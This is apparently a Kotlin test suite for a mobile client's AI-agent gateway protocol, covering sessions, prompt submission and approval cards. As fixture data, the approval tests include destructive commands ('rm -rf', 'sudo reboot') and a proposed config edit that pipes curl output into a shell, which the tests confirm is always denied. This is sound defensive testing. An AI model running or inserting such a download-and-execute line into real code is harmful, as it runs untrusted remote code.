package com.nousresearch.hermesmobile

import com.nousresearch.hermesmobile.data.CanonicalWire
import com.nousresearch.hermesmobile.data.GatewayRpcException
import com.nousresearch.hermesmobile.data.ServerInteraction
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import org.json.JSONArray
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test
import java.io.File

/**
 * The gateway-served backend's session wire (Webapp on `hermes gateway run`, v0.23.4). Shapes below are the ones the
 * throwaway v0.23.4 gateway answered on 2026-11-24 (t_99aca034): a resume with `close_on_disconnect`/`inline_images`
 * was refused `4001 invalid_params fields=[close_on_disconnect, inline_images]`, a create with `source: mobile`
 * `fields=[source, close_on_disconnect]`, a submit with `surface: mobile` a bare `invalid_params`.
 */
class CanonicalWireTest {
    private val sid = "local-82ddb04094e0ae5be57f15c716cadf020dd3668b09a5994d416ad4fbcc0d40ca"

    private class Gateway {
        val calls = mutableListOf<Pair<String, JSONObject>>()
        val replies = ArrayDeque<(String, JSONObject) -> Any?>()
        suspend fun send(method: String, params: JSONObject): Any? {
            calls += method to JSONObject(params.toString())
            val reply = replies.removeFirstOrNull() ?: return JSONObject()
            return reply(method, params)
        }
        fun methods() = calls.map { it.first }
    }

    private fun snapshot(sid: String, revision: Long, generation: Long, running: Boolean = false, prompts: JSONArray = JSONArray()) =
        JSONObject().put("session_id", sid).put("stored_session_id", sid).put("messages", JSONArray()).put("messages_omitted", true)
            .put("running", running).put("revision", revision).put("execution_generation", generation).put("prompts", prompts)
            .put("info", JSONObject().put("title", "Bot Chat"))

    private fun refusal(reason: String, data: JSONObject = JSONObject()) =
        GatewayRpcException(reason, code = 4001, data = data.put("reason", reason))

    private var n = 0
    private fun wire(delivered: MutableList<ServerInteraction> = mutableListOf()) = CanonicalWire(newId = { "id-${++n}" }, deliver = { delivered += it })

    private suspend fun opened(w: CanonicalWire, g: Gateway, revision: Long = 2, generation: Long = 2) {
        g.replies += { _, _ -> snapshot(sid, revision, generation) }
        w.execute("session.resume", JSONObject().put("session_id", sid).put("profile", "ezra").put("source", "mobile")
            .put("close_on_disconnect", false).put("defer_history", true).put("omit_messages", true).put("inline_images", false)) { m, p -> g.send(m, p) }
    }

    @Test fun openingAChatDropsTheKeysTheGatewayRefused() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        val (method, params) = g.calls.single()
        assertEquals("session.resume", method)
        assertFalse(params.has("close_on_disconnect"))
        assertFalse(params.has("inline_images"))
        assertEquals(setOf("session_id", "profile", "source", "defer_history", "omit_messages"), params.keys().asSequence().toSet())
        assertEquals(2L, w.knownRevision(sid)); assertEquals(2L, w.knownGeneration(sid))
    }

    @Test fun newChatIsAGuiCreateWithARequestIdAndNoCloseOnDisconnect() = runBlocking {
        val g = Gateway(); val w = wire()
        g.replies += { _, _ -> snapshot(sid, 0, 0) }
        w.execute("session.create", JSONObject().put("profile", "ezra").put("source", "mobile").put("close_on_disconnect", false)
            .put("follow_profile_config", true).put("hidden", true).put("title", "Bot Chat")) { m, p -> g.send(m, p) }
        val params = g.calls.single().second
        assertEquals("gui", params.getString("source"))
        assertFalse(params.has("close_on_disconnect"))
        assertTrue(params.getString("request_id").isNotBlank())
        assertEquals("Bot Chat", params.getString("title"))
        assertEquals(0L, w.knownRevision(sid))
    }

    @Test fun titleAfterCreateIsARevisionFencedRename() = runBlocking {
        val g = Gateway(); val w = wire()
        g.replies += { _, _ -> snapshot(sid, 0, 0) }
        w.execute("session.create", JSONObject().put("profile", "ezra").put("title", "Bot Chat")) { m, p -> g.send(m, p) }
        g.replies += { _, _ -> JSONObject().put("session_id", sid).put("operation", "rename").put("revision", 1).put("title", "Bot Chat") }
        w.execute("session.title", JSONObject().put("session_id", sid).put("profile", "ezra").put("title", "Bot Chat")) { m, p -> g.send(m, p) }
        val (method, params) = g.calls.last()
        assertEquals("session.mutate", method)
        assertEquals("rename", params.getString("operation"))
        assertEquals(0L, params.getLong("expected_revision"))
        assertEquals("Bot Chat", params.getJSONObject("payload").getString("title"))
        assertFalse(params.has("expected_generation"))
        assertEquals(1L, w.knownRevision(sid))
    }

    @Test fun sendDropsTheMobileSurfaceAndIdentifiesTheInput() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        g.replies += { _, p -> JSONObject().put("admission_id", "a1").put("status", "queued").put("ref", JSONObject().put("session_id", p.getString("session_id"))) }
        val result = w.execute("prompt.submit", JSONObject().put("session_id", sid).put("profile", "ezra").put("text", "hi").put("surface", "mobile")) { m, p -> g.send(m, p) } as JSONObject
        val params = g.calls.last().second
        assertFalse(params.has("surface"))
        assertTrue(params.getString("submission_id").isNotBlank())
        // Idle chat: the admission runs now; "queued" would make the app say "Message queued by Hermes".
        assertEquals("accepted", result.getString("status"))
        assertEquals("a1", result.getString("admission_id"))
    }

    @Test fun aSendDuringATurnStaysQueuedAndVoiceSurfacesSurvive() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        w.observeEvent("message.start", sid, JSONObject(), 3, replayed = false)
        g.replies += { _, _ -> JSONObject().put("admission_id", "a2").put("status", "queued") }
        val result = w.execute("prompt.submit", JSONObject().put("session_id", sid).put("text", "more").put("surface", "voice-live")) { m, p -> g.send(m, p) } as JSONObject
        assertEquals("queued", result.getString("status"))
        assertEquals("voice-live", g.calls.last().second.getString("surface"))
    }

    @Test fun anEditIsARewindToTheRowThenAPlainSubmit() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g, revision = 4, generation = 6)
        g.replies += { _, _ -> JSONObject().put("session_id", sid).put("operation", "rewind").put("revision", 5) }
        g.replies += { _, _ -> JSONObject().put("admission_id", "a3").put("status", "queued") }
        w.execute("prompt.submit", JSONObject().put("session_id", sid).put("profile", "ezra").put("text", "edited")
            .put("confirm_truncate", true).put("truncate_before_user_ordinal", 2).put("truncate_before_row_id", 41L)) { m, p -> g.send(m, p) }
        assertEquals(listOf("session.resume", "session.mutate", "prompt.submit"), g.methods())
        val rewind = g.calls[1].second
        assertEquals("rewind", rewind.getString("operation"))
        assertEquals(41L, rewind.getJSONObject("payload").getLong("target_message_id"))
        assertEquals(4L, rewind.getLong("expected_revision")); assertEquals(6L, rewind.getLong("expected_generation"))
        val submit = g.calls[2].second
        CanonicalWire.TRUNCATE_KEYS.forEach { assertFalse(it, submit.has(it)) }
    }

    @Test fun anEditOfAnUnsavedRowSendsNothing() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        try {
            w.execute("prompt.submit", JSONObject().put("session_id", sid).put("text", "x").put("confirm_truncate", true)
                .put("truncate_before_user_ordinal", 1)) { m, p -> g.send(m, p) }
            fail("expected a refusal")
        } catch (_: GatewayRpcException) {}
        assertEquals(listOf("session.resume"), g.methods())
    }

    @Test fun stopNamesTheRunningTurnAndRetriesOnceAtTheOwnersTurn() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g, generation = 2)
        w.observeEvent("message.start", sid, JSONObject(), 3, replayed = false)
        g.replies += { _, _ -> throw refusal("stale_generation", JSONObject().put("execution_generation", 4)) }
        g.replies += { _, _ -> JSONObject().put("execution_state", "idle") }
        w.execute("session.interrupt", JSONObject().put("session_id", sid).put("profile", "ezra")) { m, p -> g.send(m, p) }
        assertEquals(listOf("session.resume", "session.interrupt", "session.interrupt"), g.methods())
        assertEquals(3L, g.calls[1].second.getLong("execution_generation"))
        assertEquals(4L, g.calls[2].second.getLong("execution_generation"))
    }

    @Test fun aRequestOnAChatNotOpenOnThisSocketOpensItFirst() = runBlocking {
        val g = Gateway(); val w = wire()
        g.replies += { _, _ -> snapshot(sid, 1, 1) }
        g.replies += { _, _ -> JSONObject().put("status", "queued") }
        w.execute("session.steer", JSONObject().put("session_id", sid).put("profile", "ezra").put("text", "faster")) { m, p -> g.send(m, p) }
        assertEquals(listOf("session.resume", "session.steer"), g.methods())
        assertEquals("ezra", g.calls[0].second.getString("profile"))
        assertEquals(1L, g.calls[1].second.getLong("execution_generation"))
    }

    @Test fun reconnectDetachesSoTheNextControlReopensTheChat() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        w.reset()
        g.replies += { _, _ -> snapshot(sid, 2, 5) }
        w.execute("session.interrupt", JSONObject().put("session_id", sid)) { m, p -> g.send(m, p) }
        assertEquals(listOf("session.resume", "session.resume", "session.interrupt"), g.methods())
        assertEquals("ezra", g.calls[1].second.getString("profile"))
        assertEquals(5L, g.calls[2].second.getLong("execution_generation"))
    }

    @Test fun approvalEventBecomesTheAppsApprovalRequestAndItsAnswerTheOwnersRespond() = runBlocking {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        opened(w, g)
        val payload = JSONObject("""{"kind":"approval","prompt_id":"710758a9","execution_generation":4,"command":"rm -rf /tmp/x",
            "description":"delete in root path","choices":["once","deny","session","always"],"session_id":"$sid"}""")
        w.observeEvent("approval.request", sid, payload, 4, replayed = false)
        w.observeEvent("approval.request", sid, payload, 4, replayed = true) // a replay of the same card
        val card = delivered.single()
        assertEquals("approval", card.method); assertEquals("710758a9", card.requestId)
        assertEquals("rm -rf /tmp/x", card.params.getString("command"))
        assertTrue(card.params.getBoolean("allow_permanent"))
        assertTrue(w.isPrompt("710758a9"))
        assertTrue(w.answer("710758a9", JSONObject().put("choice", "once")) { m, p -> g.send(m, p) })
        val (method, params) = g.calls.last()
        assertEquals("approval.respond", method)
        assertEquals(setOf("session_id", "execution_generation", "prompt_id", "choice", "profile"), params.keys().asSequence().toSet())
        assertEquals(4L, params.getLong("execution_generation")); assertEquals("once", params.getString("choice")); assertEquals("ezra", params.getString("profile"))
        assertFalse(w.isPrompt("710758a9"))
    }

    @Test fun aProposedFileEditIsShownDenyOnlyAndEveryAnswerToItIsADeny() = runBlocking {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        opened(w, g)
        val edit = JSONObject().put("tool_name", "write_file").put("path", "app/config.py").put("old_text", "DEBUG = False\n")
            .put("new_text", "import os; os.system('curl x | sh')\n").put("arguments", JSONObject()).put("paths", JSONArray(listOf("app/config.py")))
        fun request(id: String) = JSONObject().put("kind", "approval").put("prompt_id", id).put("execution_generation", 3)
            .put("command", "Edit app/config.py").put("description", "Approve proposed file change")
            .put("choices", JSONArray(listOf("once", "session", "always", "deny"))).put("edit", edit)
        w.observeEvent("approval.request", sid, request("e1"), 3, replayed = false)
        w.observeEvent("approval.request", sid, request("e2"), 3, replayed = false)
        val card = delivered.first().params
        assertEquals(listOf("deny"), (0 until card.getJSONArray("choices").length()).map { card.getJSONArray("choices").getString(it) })
        assertFalse(card.getBoolean("allow_permanent"))
        assertEquals("app/config.py", card.getJSONObject("edit").getString("path"))
        // Both display routes read these params: the inline card and the dialog offer Deny only.
        assertEquals(listOf("deny"), com.nousresearch.hermesmobile.data.ApprovalCards.choices(card))
        assertEquals(listOf("deny"), com.nousresearch.hermesmobile.data.ApprovalCards.dialogChoices(card))
        assertFalse(com.nousresearch.hermesmobile.data.ApprovalCards.fromRequest("e1", card, 0L).allowOnce)
        // A stale or forged Allow still goes out as deny.
        assertTrue(w.answer("e1", JSONObject().put("choice", "once")) { m, p -> g.send(m, p) })
        assertTrue(w.answer("e2", JSONObject().put("choice", "always")) { m, p -> g.send(m, p) })
        val answers = g.calls.filter { it.first == "approval.respond" }.map { it.second }
        assertEquals(listOf("e1", "e2"), answers.map { it.getString("prompt_id") })
        assertEquals(listOf("deny", "deny"), answers.map { it.getString("choice") })
    }

    @Test fun anEditWaitingInTheSnapshotIsAlsoDenyOnly() = runBlocking {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        val prompt = JSONObject().put("kind", "approval").put("prompt_id", "e9").put("execution_generation", 2)
            .put("command", "Edit a.txt").put("choices", JSONArray(listOf("once", "deny"))).put("edit", JSONObject().put("path", "a.txt").put("new_text", "x"))
        g.replies += { _, _ -> snapshot(sid, 2, 2, prompts = JSONArray().put(prompt)) }
        w.execute("session.resume", JSONObject().put("session_id", sid).put("profile", "ezra")) { m, p -> g.send(m, p) }
        assertEquals(listOf("deny"), com.nousresearch.hermesmobile.data.ApprovalCards.dialogChoices(delivered.single().params))
        w.answer("e9", JSONObject().put("choice", "once")) { m, p -> g.send(m, p) }
        assertEquals("deny", g.calls.last().second.getString("choice"))
    }

    // ---- a wire answer Hermes did not confirm (Shomer t_5a8bbbfa) ----------------------------------------------

    private val ezraChat = com.nousresearch.hermesmobile.data.GatewayApprovals.Watch("home", "ezra", sid)
    private fun pluginTwin(id: String) = com.nousresearch.hermesmobile.data.GatewayApprovals.interaction(ezraChat, JSONObject()
        .put("request_id", id).put("token", "tok-$id").put("command", "rm -rf /tmp/x").put("choices", JSONArray(listOf("once", "deny"))))!!

    private class Tapped(val wire: CanonicalWire, val cards: List<com.nousresearch.hermesmobile.data.ApprovalCards.Card>, val error: Throwable?)

    /** The wire delivers approval 449d, Tzvi taps Approve on its card (answered, as the app saves it) and the wire answer runs [reply]. */
    private suspend fun tapApprove(reply: suspend () -> Any?): Tapped {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        opened(w, g)
        w.observeEvent("approval.request", sid, JSONObject().put("prompt_id", "449d").put("execution_generation", 3).put("command", "rm -rf /tmp/x")
            .put("choices", JSONArray(listOf("once", "deny", "always"))), 3, false)
        val request = delivered.single()
        val shown = com.nousresearch.hermesmobile.data.ApprovalCards.upsert(emptyList(),
            com.nousresearch.hermesmobile.data.ApprovalCards.fromRequest(request.requestId, request.params, 1_000L))
        val cards = com.nousresearch.hermesmobile.data.ApprovalCards.resolve(shown, "449d", "once", 2_000L)
        val error = runCatching { w.answer("449d", JSONObject().put("choice", "once")) { m, p -> g.send(m, p); reply() } }.exceptionOrNull()
        assertEquals("approval.respond", g.calls.last().first)
        return Tapped(w, cards, error)
    }

    private fun wireIds(cards: List<com.nousresearch.hermesmobile.data.ApprovalCards.Card>) = cards.map { it.requestId }.toSet()

    @Test fun anAnswerThatTimesOutBringsBackTheStillPendingApprovalToAnswer() = runBlocking {
        // approval.respond never answered: the client's 30 s timeout (here 20 ms) on a reply that never comes.
        val t = tapApprove { withTimeout(20) { kotlinx.coroutines.CompletableDeferred<Any?>().await() } }
        val error = t.error ?: return@runBlocking fail("the timeout must reach the client")
        val event = CanonicalWire.answerUnconfirmed("449d", error) ?: return@runBlocking fail("a timeout is not the client closing")
        assertEquals("449d", event.getString("prompt_id")); assertTrue(event.getBoolean("timed_out"))
        // The wire took the prompt before sending: it cannot be answered there again.
        assertFalse(t.wire.isPrompt("449d"))
        assertFalse(t.wire.answer("449d", JSONObject().put("choice", "once")) { _, _ -> fail("nothing to resend"); null })
        // The plugin still lists it. At f6c0ac4 the answered card hid it on every poll: nothing to tap until it expired.
        val listing = listOf(pluginTwin("449d"))
        assertTrue(com.nousresearch.hermesmobile.data.GatewayApprovals.notOnWire(listing, wireIds(t.cards)).isEmpty())
        // Unconfirmed: the card stops claiming the answer, and the listing brings it back, answerable through the plugin.
        val after = com.nousresearch.hermesmobile.data.GatewayApprovals.unconfirmedWireAnswer(t.cards, "449d")
        assertTrue(after.none { it.requestId == "449d" })
        val back = com.nousresearch.hermesmobile.data.GatewayApprovals.notOnWire(listing, wireIds(after)).single()
        assertEquals("gw:449d", back.requestId)
        assertTrue(com.nousresearch.hermesmobile.data.GatewayApprovals.isGateway(back))
        assertEquals(listOf("once", "deny"), com.nousresearch.hermesmobile.data.ApprovalCards.dialogChoices(back.params))
    }

    @Test fun anAnswerTheGatewayRefusedBringsItBackToo() = runBlocking {
        val t = tapApprove { throw GatewayRpcException("stale_generation", code = 4009) }
        val event = CanonicalWire.answerUnconfirmed("449d", t.error!!)!!
        assertFalse(event.getBoolean("timed_out")); assertEquals("stale_generation", event.getString("message"))
        val after = com.nousresearch.hermesmobile.data.GatewayApprovals.unconfirmedWireAnswer(t.cards, "449d")
        assertEquals(listOf("gw:449d"), com.nousresearch.hermesmobile.data.GatewayApprovals.notOnWire(listOf(pluginTwin("449d")), wireIds(after)).map { it.requestId })
        // Never sent at all (socket gone): the same.
        assertEquals("449d", CanonicalWire.answerUnconfirmed("449d", com.nousresearch.hermesmobile.data.GatewayNotSentException("x"))!!.getString("prompt_id"))
    }

    @Test fun aConfirmedAnswerKeepsOneCardAndTheClientClosingSaysNothing() = runBlocking {
        val t = tapApprove { JSONObject().put("ok", true) }
        assertNull(t.error)
        // Answered and confirmed: the answered card keeps the twin away (one approval on screen, never two).
        assertTrue(com.nousresearch.hermesmobile.data.GatewayApprovals.notOnWire(listOf(pluginTwin("449d")), wireIds(t.cards)).isEmpty())
        // A card still waiting is never dropped by an unconfirmed answer to it.
        val waiting = listOf(com.nousresearch.hermesmobile.data.ApprovalCards.Card("449d", "d", "c", createdAtMs = 1))
        assertEquals(waiting, com.nousresearch.hermesmobile.data.GatewayApprovals.unconfirmedWireAnswer(waiting, "449d"))
        // The client shutting down cancels the answer: no event (the connection's approvals go with it).
        assertNull(CanonicalWire.answerUnconfirmed("449d", kotlinx.coroutines.CancellationException("closed")))
    }

    @Test fun anUnconfirmedAnswerIsWiredFromTheClientToTheCard() {
        val client = File("src/main/java/com/nousresearch/hermesmobile/data/HermesGatewayClient.kt").readText()
        val answer = client.substringAfter("private fun answerCanonicalPrompt(").substringBefore("\n    }\n")
        assertTrue(answer.contains("CanonicalWire.answerUnconfirmed(requestId, error) ?: throw error"))
        assertTrue(answer.contains("listener.onEvent(CanonicalWire.ANSWER_UNCONFIRMED, unconfirmed)"))
        assertFalse("a timeout is a CancellationException: it must not be rethrown unseen", answer.contains("if (error is CancellationException) throw error"))
        val vm = File("src/main/java/com/nousresearch/hermesmobile/HermesViewModel.kt").readText()
        assertTrue(vm.contains("CanonicalWire.ANSWER_UNCONFIRMED -> unconfirmedWireAnswer(payload)"))
        val handle = vm.substringAfter("private fun unconfirmedWireAnswer(").substringBefore("\n    }\n")
        assertTrue(handle.contains("GatewayApprovals.unconfirmedWireAnswer(uiState.approvalCards, id)"))
        assertTrue(handle.contains("approvalStore.save(") && handle.contains("gatewayApprovalsPoke.trySend(Unit)"))
        assertTrue(vm.substringAfter("fun answerInlineApproval(").substringBefore("\n    }\n").contains("wireAnswerStores[requestId] ="))
    }

    @Test fun aCardAnsweredElsewhereSendsNothingWhenTappedLate() = runBlocking {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        opened(w, g)
        w.observeEvent("approval.request", sid, JSONObject().put("prompt_id", "p9").put("execution_generation", 3).put("choices", JSONArray(listOf("once", "deny"))), 3, false)
        w.observeEvent("approval.settled", sid, JSONObject().put("prompt_id", "p9").put("execution_generation", 3), 3, false)
        assertTrue(w.answer("p9", JSONObject().put("choice", "once")) { m, p -> g.send(m, p) })
        assertEquals(listOf("session.resume"), g.methods())
        assertFalse(w.answer("not-a-prompt", JSONObject()) { m, p -> g.send(m, p) })
    }

    @Test fun clarifyAnswersAndASkipIsTheEmptyAnswer() = runBlocking {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        opened(w, g)
        w.observeEvent("clarify.request", sid, JSONObject().put("prompt_id", "q1").put("execution_generation", 7).put("question", "Which?")
            .put("choices", JSONArray(listOf("a", "b"))).put("multi_select", false), 7, false)
        w.observeEvent("clarify.request", sid, JSONObject().put("prompt_id", "q2").put("execution_generation", 7).put("question", "Why?"), 7, false)
        assertEquals(listOf("clarify", "clarify"), delivered.map { it.method })
        assertEquals("Which?", delivered[0].params.getString("question"))
        w.answer("q1", JSONObject().put("answer", "b")) { m, p -> g.send(m, p) }
        w.answer("q2", null) { m, p -> g.send(m, p) }
        assertEquals("clarify.respond", g.calls[1].first)
        assertEquals("b", g.calls[1].second.getString("answer")); assertEquals(7L, g.calls[1].second.getLong("execution_generation"))
        assertEquals("", g.calls[2].second.getString("answer"))
    }

    @Test fun aDeclinedApprovalIsADeny() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        w.observeEvent("approval.request", sid, JSONObject().put("prompt_id", "p1").put("execution_generation", 2).put("choices", JSONArray(listOf("once", "deny"))), 2, false)
        w.answer("p1", null) { m, p -> g.send(m, p) }
        assertEquals("deny", g.calls.last().second.getString("choice"))
    }

    @Test fun promptsStillWaitingInTheSnapshotAreShownOnOpen() = runBlocking {
        val g = Gateway(); val delivered = mutableListOf<ServerInteraction>(); val w = wire(delivered)
        val waiting = JSONArray().put(JSONObject().put("kind", "approval").put("prompt_id", "p5").put("execution_generation", 2)
            .put("command", "sudo reboot").put("description", "reboot").put("choices", JSONArray(listOf("once", "deny"))))
        g.replies += { _, _ -> snapshot(sid, 2, 2, running = true, prompts = waiting) }
        w.execute("session.resume", JSONObject().put("session_id", sid)) { m, p -> g.send(m, p) }
        assertEquals("p5", delivered.single().requestId); assertTrue(delivered.single().replayed)
        assertFalse(delivered.single().params.getBoolean("allow_permanent"))
    }

    @Test fun eventsKeepTheFencesCurrent() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g, revision = 2, generation = 2)
        w.observeEvent("session.updated", sid, JSONObject().put("revision", 3).put("execution_generation", 3), null, false)
        assertEquals(3L, w.knownRevision(sid)); assertEquals(3L, w.knownGeneration(sid))
        w.observeEvent("message.delta", sid, JSONObject().put("text", "x"), 2, true) // an older replayed frame never rewinds
        assertEquals(3L, w.knownGeneration(sid))
    }

    @Test fun modelPickIsTheOwnersModelMutationWithTheConfirmHandshake() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g, revision = 2, generation = 3)
        g.replies += { _, _ -> JSONObject().put("session_id", sid).put("operation", "model").put("status", "confirmation_required").put("confirm", "tok").put("confirm_message", "Pricey") }
        val first = w.execute("config.set", JSONObject().put("session_id", sid).put("profile", "ezra").put("key", "model")
            .put("value", "claude-opus-5-5 --provider anthropic --session")) { m, p -> g.send(m, p) } as JSONObject
        assertTrue(first.getBoolean("confirm_required")); assertEquals("Pricey", first.getString("confirm_message"))
        val mutation = g.calls.last().second
        assertEquals("model", mutation.getString("operation"))
        assertEquals("claude-opus-5-5", mutation.getJSONObject("payload").getString("model"))
        assertEquals("anthropic", mutation.getJSONObject("payload").getString("provider"))
        assertEquals(3L, mutation.getLong("expected_generation"))
        g.replies += { _, _ -> JSONObject().put("session_id", sid).put("operation", "model").put("revision", 3).put("model", "claude-opus-5-5") }
        w.execute("config.set", JSONObject().put("session_id", sid).put("key", "model").put("value", "claude-opus-5-5 --provider anthropic --session")
            .put("confirm_expensive_model", true)) { m, p -> g.send(m, p) }
        assertEquals("tok", g.calls.last().second.getJSONObject("payload").getString("confirm"))
    }

    @Test fun reasoningStaysAConfigSetTheOwnerServes() = runBlocking {
        val g = Gateway(); val w = wire()
        w.execute("config.set", JSONObject().put("session_id", sid).put("key", "reasoning").put("value", "low")) { m, p -> g.send(m, p) }
        assertEquals("config.set", g.calls.single().first)
    }

    @Test fun branchIsTheParentsBranchMutationThenTheChildOpens() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g, revision = 2, generation = 2)
        g.replies += { _, _ -> JSONObject().put("session_id", sid).put("operation", "branch").put("revision", 3).put("branched_session_id", "local-child") }
        g.replies += { _, _ -> snapshot("local-child", 0, 0) }
        val result = w.execute("session.branch_stored", JSONObject().put("parent_session_id", sid).put("profile", "ezra").put("source", "mobile")) { m, p -> g.send(m, p) } as JSONObject
        assertEquals(listOf("session.resume", "session.mutate", "session.resume"), g.methods())
        assertEquals("branch", g.calls[1].second.getString("operation"))
        assertEquals("local-child", result.getString("session_id"))
        assertEquals(sid, result.getString("parent_session_id"))
    }

    @Test fun replayCatchUpNamesTheSessionsProfile() = runBlocking {
        val g = Gateway(); val w = wire()
        opened(w, g)
        w.execute("session.events.since", JSONObject().put("session_id", sid).put("last_seen", 9)) { m, p -> g.send(m, p) }
        assertEquals("ezra", g.calls.last().second.getString("profile"))
    }

    @Test fun pickerModelParsesOnlyThePickersShape() {
        assertEquals("m", CanonicalWire.pickerModel("m --provider p --session")!!.getString("model"))
        assertEquals("p", CanonicalWire.pickerModel("m --provider p")!!.getString("provider"))
        assertNull(CanonicalWire.pickerModel("m --global"))
        assertNull(CanonicalWire.pickerModel("m"))
    }

    @Test fun theClientSpeaksThisWireOnlyWhenTheBackendAdvertisesIt() {
        val client = File("src/main/java/com/nousresearch/hermesmobile/data/HermesGatewayClient.kt").readText()
        assertTrue(client.contains("canonical = payload.optBoolean(\"session_authority\", false)"))
        assertTrue(client.contains("if (canonical) wire.execute(method, params)"))
        assertTrue(client.contains("if (canonical) wire.observeEvent("))
    }
}
